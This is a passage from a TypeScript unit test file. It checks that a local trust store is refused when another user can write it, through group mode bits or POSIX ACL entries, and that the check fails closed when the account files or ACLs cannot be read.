      expect(isPrivateGroup(db("", "pal:x:1002:1000::/home/pal:/bin/sh\n"), 1000, 1000)).toBe(false); // another account's primary group
      expect(isPrivateGroup(db(""), 1000, 50)).toBe(false); // a group that is not the primary one
      expect(isPrivateGroup(db(""), 1000, 0)).toBe(false);
      expect(isPrivateGroup(db(""), 1005, 1005)).toBe(false); // a user the database doesn't list
      expect(isPrivateGroup({ passwd: "", group: "" }, 1000, 1000)).toBe(false);
    });

    it.skipIf(process.platform === "win32" || process.getuid?.() === 0)("accepts group write by the owner's private group, and refuses it otherwise", async () => {
      const { d, folder, accounts } = await groupWritable(0o770);
      expect(await readRecord({ ...d, accounts: accounts("") }, "/r/.git")).not.toBeNull();
      expect(await readRecord({ ...d, accounts: accounts("me") }, "/r/.git")).not.toBeNull();
      await refused({ ...d, accounts: accounts("me,other") }, folder, /another user can write/);
      await refused({ ...d, accounts: accounts("", "pal:x:1999:" + (await stat(d.home)).gid + "::/h:/bin/sh\n") }, folder, /another user can write/);
      await refused({ ...d, accounts: async () => null }, folder, /can't be checked \(the passwd and group files can't be read\)/); // review 229 C1
      await refused({ ...d, accounts: async () => { throw new Error("no passwd"); } }, folder, /can't be checked \(no passwd\)/);
    });

    it.skipIf(process.platform === "win32" || process.getuid?.() === 0)("an unreadable passwd or group file is its own reason, and a plain mode needs neither (review 229 C1)", async () => {
      const { d, folder } = await groupWritable(0o700);
      const unreadable = async () => null;
      expect(await readRecord({ ...d, accounts: unreadable, acls: async () => null }, "/r/.git")).not.toBeNull(); // no group bit: the files are never asked for
      await chmod(join(d.home, ".shadow-army"), 0o770);
      await refused({ ...d, accounts: unreadable }, folder, /the passwd and group files can't be read/);
      await expect(readRecord({ ...d, accounts: unreadable }, "/r/.git")).rejects.not.toThrow(/another user can write/);
    });

    it.skipIf(process.platform === "win32" || process.getuid?.() === 0)("refuses other write whatever the group, and a group that is not the owner's own", async () => {
      const { d, folder, accounts } = await groupWritable(0o772);
      await refused({ ...d, accounts: accounts("") }, folder, /another user can write/);
      const other = await groupWritable(0o770);
      const uid = process.getuid?.() ?? 0;
      await refused({ ...other.d, accounts: async () => ({ passwd: `me:x:${uid}:${uid + 7777}::/h:/bin/sh\n`, group: "" }) }, other.folder, /another user can write/);
    });
  });

  describe("POSIX ACLs (review 227 C3)", () => {
    const text = (...lines: string[]) => ["# file: store", "# owner: me", "# group: me", "user::rwx", ...lines, "other::---", ""].join("\n");
    it("names the users and groups an ACL lets write, by their effective rights", () => {
      expect(aclWriters(text("group::---"))).toEqual([]);
      expect(aclWriters(text("user:1005:rw-", "group::r-x", "mask::rwx"))).toEqual([{ kind: "user", id: 1005 }]);
      expect(aclWriters(text("user:1005:rw-\t#effective:r--", "mask::r--"))).toEqual([]); // the mask takes the write away
      expect(aclWriters(text("group:77:-w-"))).toEqual([{ kind: "group", id: 77 }]);
      expect(aclWriters(text("user:1005:r-x", "group:77:r--"))).toEqual([]);
      expect(aclWriters(text("default:user:1005:rwx", "default:mask::rwx"))).toEqual([]); // only files made later
      expect(aclWriters(text("user:1005:rwx\r", "group:88:rwx\r"))).toEqual([{ kind: "user", id: 1005 }, { kind: "group", id: 88 }]);
    });
    it("throws on a named line it can't read, never counting it as no writer", () => {
      expect(() => aclWriters(text("user:alice:rwx"))).toThrow(/can't be read/);
      expect(() => aclWriters(text("group:77:???"))).toThrow(/can't be read/);
    });
    it("runs no ACL read off Linux", async () => {
      expect(await readAcl("/anywhere", "darwin")).toBeNull();
      expect(await readAcl("/anywhere", "win32")).toBeNull();
    });

    // The store is owner-only by mode here, so only an ACL entry can open it to another user.
    const unprivileged = process.platform === "win32" || process.getuid?.() === 0;
    const mine = async (home: string) => {
      const uid = process.getuid?.() ?? 0, gid = (await stat(home)).gid;
      return { uid, gid, accounts: async (): Promise<AccountDb> => ({ passwd: `me:x:${uid}:${gid}::/h:/bin/sh\n`, group: `me:x:${gid}:\n` }) };
    };
    it.skipIf(unprivileged)("refuses an extra user or group with write, naming the path, and accepts read-only entries", async () => {
      const { d, folder } = await groupWritable(0o700);
      const { uid, gid, accounts } = await mine(d.home);
      const acls = (body: string) => async () => text(body);
      expect(await readRecord({ ...d, accounts, acls: async () => null }, "/r/.git")).not.toBeNull();
      expect(await readRecord({ ...d, accounts, acls: acls(`user:${uid + 1}:r-x`) }, "/r/.git")).not.toBeNull();
      expect(await readRecord({ ...d, accounts, acls: acls(`user:${uid}:rwx`) }, "/r/.git")).not.toBeNull(); // the owner's own entry
      expect(await readRecord({ ...d, accounts, acls: acls(`group:${gid}:rwx`) }, "/r/.git")).not.toBeNull(); // the owner's private group
      await refused({ ...d, accounts, acls: acls(`user:${uid + 1}:rwx`) }, folder, /another user can write/);
      await refused({ ...d, accounts, acls: acls(`group:${gid + 1}:-w-`) }, folder, /another user can write/);
    });
    it.skipIf(unprivileged)("fails closed on an ACL it can't read, and on a named group when the account files are unreadable", async () => {
      const { d, folder } = await groupWritable(0o700);
      const { accounts } = await mine(d.home);
      await refused({ ...d, accounts, acls: async () => { throw new Error("getfacl: Operation not supported"); } }, folder, /can't be checked \(getfacl: Operation not supported\)/);
      await refused({ ...d, accounts, acls: async () => text("user:bob:rwx") }, folder, /can't be checked \(the ACL line .* can't be read\)/);
      await refused({ ...d, accounts: async () => null, acls: async () => text("group:5:rwx") }, folder, /the passwd and group files can't be read/);
    });
    const real = process.platform === "linux" && spawnSync("setfacl", ["--version"]).status === 0;
    it.skipIf(unprivileged || !real)("reads a real ACL through getfacl", async (context) => {
      const { d, folder } = await groupWritable(0o700);
      const { uid, accounts } = await mine(d.home);
      const trustDir = join(d.home, ".shadow-army", "trust");
      if (spawnSync("setfacl", ["-m", `u:${uid + 1}:rwx`, trustDir]).status !== 0) return context.skip(); // a file system without ACLs
      await refused({ ...d, accounts }, folder, /another user can write .*trust;/);
      expect(spawnSync("setfacl", ["-m", `u:${uid + 1}:r-x`, trustDir]).status).toBe(0);
      expect(await readRecord({ ...d, accounts }, "/r/.git")).not.toBeNull();
    });
  });
});
